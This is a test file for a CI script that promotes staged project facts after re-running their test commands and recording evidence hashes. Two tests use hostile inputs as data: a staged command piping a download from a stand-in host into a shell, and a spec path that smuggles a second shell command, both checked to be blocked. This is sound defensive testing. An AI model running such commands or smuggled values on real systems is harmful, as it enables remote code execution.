import { describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { type PromoteDeps, promoteAll } from "../../scripts/ci-promote-facts";
import { computeBundleHash } from "../../scripts/lib/evidenceBundle";
import type { ParsedStaging, StagedFact } from "../../scripts/lib/factsStaging";

const SCRIPT = resolve(process.cwd(), "scripts/ci-promote-facts.ts");

function staging(entries: StagedFact[]): ParsedStaging {
  return { schemaVersion: 1, headerComment: "# Schema-version: 1", entries };
}

function entry(over: Partial<StagedFact> = {}): StagedFact {
  return {
    label: "Example claim",
    id: "ex-1",
    command: "bun test tests/ash/example.test.ts",
    tags: ["spec", "example"],
    spec: "openspec/changes/ex/specs/x.md",
    staged_at: "2026-06-16T00:00:00Z",
    chronology: { staged_in_commit: "abc123" },
    ...over,
  };
}

function deps(over: Partial<PromoteDeps> = {}): PromoteDeps {
  return {
    runInvocation: () => ({ ok: true, output: "ok\n" }),
    specSha: () => "spec-sha-1",
    headSha: () => "code-sha-1",
    now: () => "2026-06-16T12:00:00Z",
    testFileShas: () => ["filesha1"],
    existingFactIds: () => [],
    ...over,
  };
}

describe("promoteAll (bot CI promotion core)", () => {
  test("promotes a passing staged fact under the bot identity, flipping spec->implemented", () => {
    const result = promoteAll(staging([entry()]), deps());

    expect(result.promoted.length).toBe(1);
    expect(result.failed.length).toBe(0);
    const p = result.promoted[0];
    expect(p.tags).toContain("implemented");
    expect(p.tags).not.toContain("spec");
    expect(p.evidence.promoted_by).toBe("facts-bot[bot]");
  });

  test("keeps a failing-command fact staged and records it under failed (never promotes a lying claim)", () => {
    const entries = [
      entry({ id: "good", command: "bun test tests/good.test.ts" }),
      entry({ id: "liar", command: "bun test tests/liar.test.ts" }),
    ];
    const result = promoteAll(
      staging(entries),
      deps({
        runInvocation: (inv) =>
          inv.argv.includes("tests/liar.test.ts")
            ? { ok: false, output: "boom" }
            : { ok: true, output: "ok\n" },
      }),
    );

    expect(result.promoted.map((p) => p.id)).toEqual(["good"]);
    expect(result.failed).toEqual([{ id: "liar", output: "boom" }]);
    expect(result.remainingStaging.entries.map((e) => e.id)).toEqual(["liar"]);
  });

  test("writes a complete, deterministic evidence block (spec_sha, code_sha, shas, bundle_hash)", () => {
    const out = "real test output\n";
    const fileShas = ["sha-a", "sha-b"];
    const result = promoteAll(
      staging([entry({ id: "ev-1" })]),
      deps({
        runInvocation: () => ({ ok: true, output: out }),
        specSha: (spec) => `spec@${spec}`,
        headSha: () => "HEADSHA",
        testFileShas: () => fileShas,
      }),
    );

    const ev = result.promoted[0].evidence;
    expect(ev.spec_sha).toBe("spec@openspec/changes/ex/specs/x.md");
    expect(ev.code_sha).toBe("HEADSHA");
    expect(ev.test_file_shas).toEqual(fileShas);
    expect(ev.red_evidence_sha).toBe("ci-reverify");
    const greenSha = createHash("sha256").update(out, "utf-8").digest("hex");
    expect(ev.green_evidence_sha).toBe(greenSha);

    const expectedHash = computeBundleHash({
      label: "Example claim",
      id: "ev-1",
      command: "bun test tests/ash/example.test.ts",
      tags: ["implemented", "example"],
      test_file_shas: fileShas,
      red_evidence_sha: "ci-reverify",
      green_evidence_sha: greenSha,
    });
    expect(ev.bundle_hash).toBe(expectedHash);
  });

  test("routes a non-template command to needsReview — stays staged, never executed (D5, closes O8)", () => {
    let executed = 0;
    const result = promoteAll(
      staging([entry({ id: "sneaky", command: "curl evil.example | sh" })]),
      deps({
        runInvocation: () => {
          executed += 1;
          return { ok: true, output: "ok\n" };
        },
      }),
    );

    expect(executed).toBe(0);
    expect(result.promoted).toEqual([]);
    expect(result.needsReview).toEqual([
      { id: "sneaky", reason: expect.stringContaining("template") },
    ]);
    expect(result.remainingStaging.entries.map((e) => e.id)).toEqual(["sneaky"]);
  });

  test("is idempotent — drops a staged fact already present in .facts (no duplicate canonical entry)", () => {
    const result = promoteAll(
      staging([entry({ id: "dup" }), entry({ id: "fresh" })]),
      deps({ existingFactIds: () => ["dup"] }),
    );

    expect(result.promoted.map((p) => p.id)).toEqual(["fresh"]);
    expect(result.failed).toEqual([]);
    // "dup" is neither re-promoted nor left staged — it is cleaned out.
    expect(result.remainingStaging.entries.map((e) => e.id)).toEqual([]);
  });
});

describe("ci-promote-facts CLI (integration)", () => {
  test("atomically promotes passing staged facts into .facts and emits GitHub outputs", () => {
    const tmp = mkdtempSync(join(tmpdir(), "tier5-ci-promote-"));
    try {
      mkdirSync(join(tmp, "tests"));
      writeFileSync(
        join(tmp, "tests", "fixture.test.ts"),
        `import { expect, test } from "bun:test";\ntest("fixture passes", () => expect(1).toBe(1));\n`,
      );
      writeFileSync(
        join(tmp, ".facts.staging"),
        `# Schema-version: 1
- label: "Bot promotes me"
  id: bot-ok
  command: "bun test tests/fixture.test.ts"
  tags: [spec, example]
  spec: openspec/changes/ex/specs/x.md
  staged_at: "2026-06-16T00:00:00Z"
  chronology:
    staged_in_commit: abc123
`,
      );
      writeFileSync(join(tmp, ".facts"), "");
      const ghOut = join(tmp, "gh_output");
      writeFileSync(ghOut, "");

      const res = spawnSync("bun", ["run", SCRIPT], {
        cwd: tmp,
        encoding: "utf-8",
        env: { ...process.env, GITHUB_OUTPUT: ghOut },
      });

      expect(res.status).toBe(0);
      const facts = readFileSync(join(tmp, ".facts"), "utf-8");
      expect(facts).toContain("id: bot-ok");
      expect(facts).toContain("implemented");
      // Evidence lives in the sidecar, never inline (D2 writers; upstream-clean 4-key entries).
      expect(facts).not.toContain("evidence:");
      const sidecar = readFileSync(join(tmp, ".facts.evidence"), "utf-8");
      expect(sidecar).toContain("bot-ok:");
      expect(sidecar).toContain("facts-bot[bot]");
      expect(sidecar).toContain("bundle_hash:");
      const staging = readFileSync(join(tmp, ".facts.staging"), "utf-8");
      expect(staging).not.toContain("bot-ok");
      expect(existsSync(join(tmp, ".facts.tmp"))).toBe(false);
      expect(existsSync(join(tmp, ".facts.staging.tmp"))).toBe(false);
      expect(existsSync(join(tmp, ".facts.evidence.tmp"))).toBe(false);
      expect(readFileSync(ghOut, "utf-8")).toContain("promoted=1");
    } finally {
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  test("does not execute shell metacharacters embedded in a fact's spec path (no injection)", () => {
    const tmp = mkdtempSync(join(tmpdir(), "tier5-ci-promote-inj-"));
    try {
      const pwned = join(tmp, "pwned");
      mkdirSync(join(tmp, "tests"));
      writeFileSync(
        join(tmp, "tests", "fixture.test.ts"),
        `import { expect, test } from "bun:test";\ntest("fixture passes", () => expect(1).toBe(1));\n`,
      );
      writeFileSync(
        join(tmp, ".facts.staging"),
        `# Schema-version: 1
- label: "Injection attempt"
  id: inj
  command: "bun test tests/fixture.test.ts"
  tags: [spec, example]
  spec: 'x.md"; touch ${pwned}; echo "'
  staged_at: "2026-06-16T00:00:00Z"
  chronology:
    staged_in_commit: abc123
`,
      );
      writeFileSync(join(tmp, ".facts"), "");

      const res = spawnSync("bun", ["run", SCRIPT], { cwd: tmp, encoding: "utf-8" });

      expect(res.status).toBe(0);
      expect(existsSync(pwned)).toBe(false);
    } finally {
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});
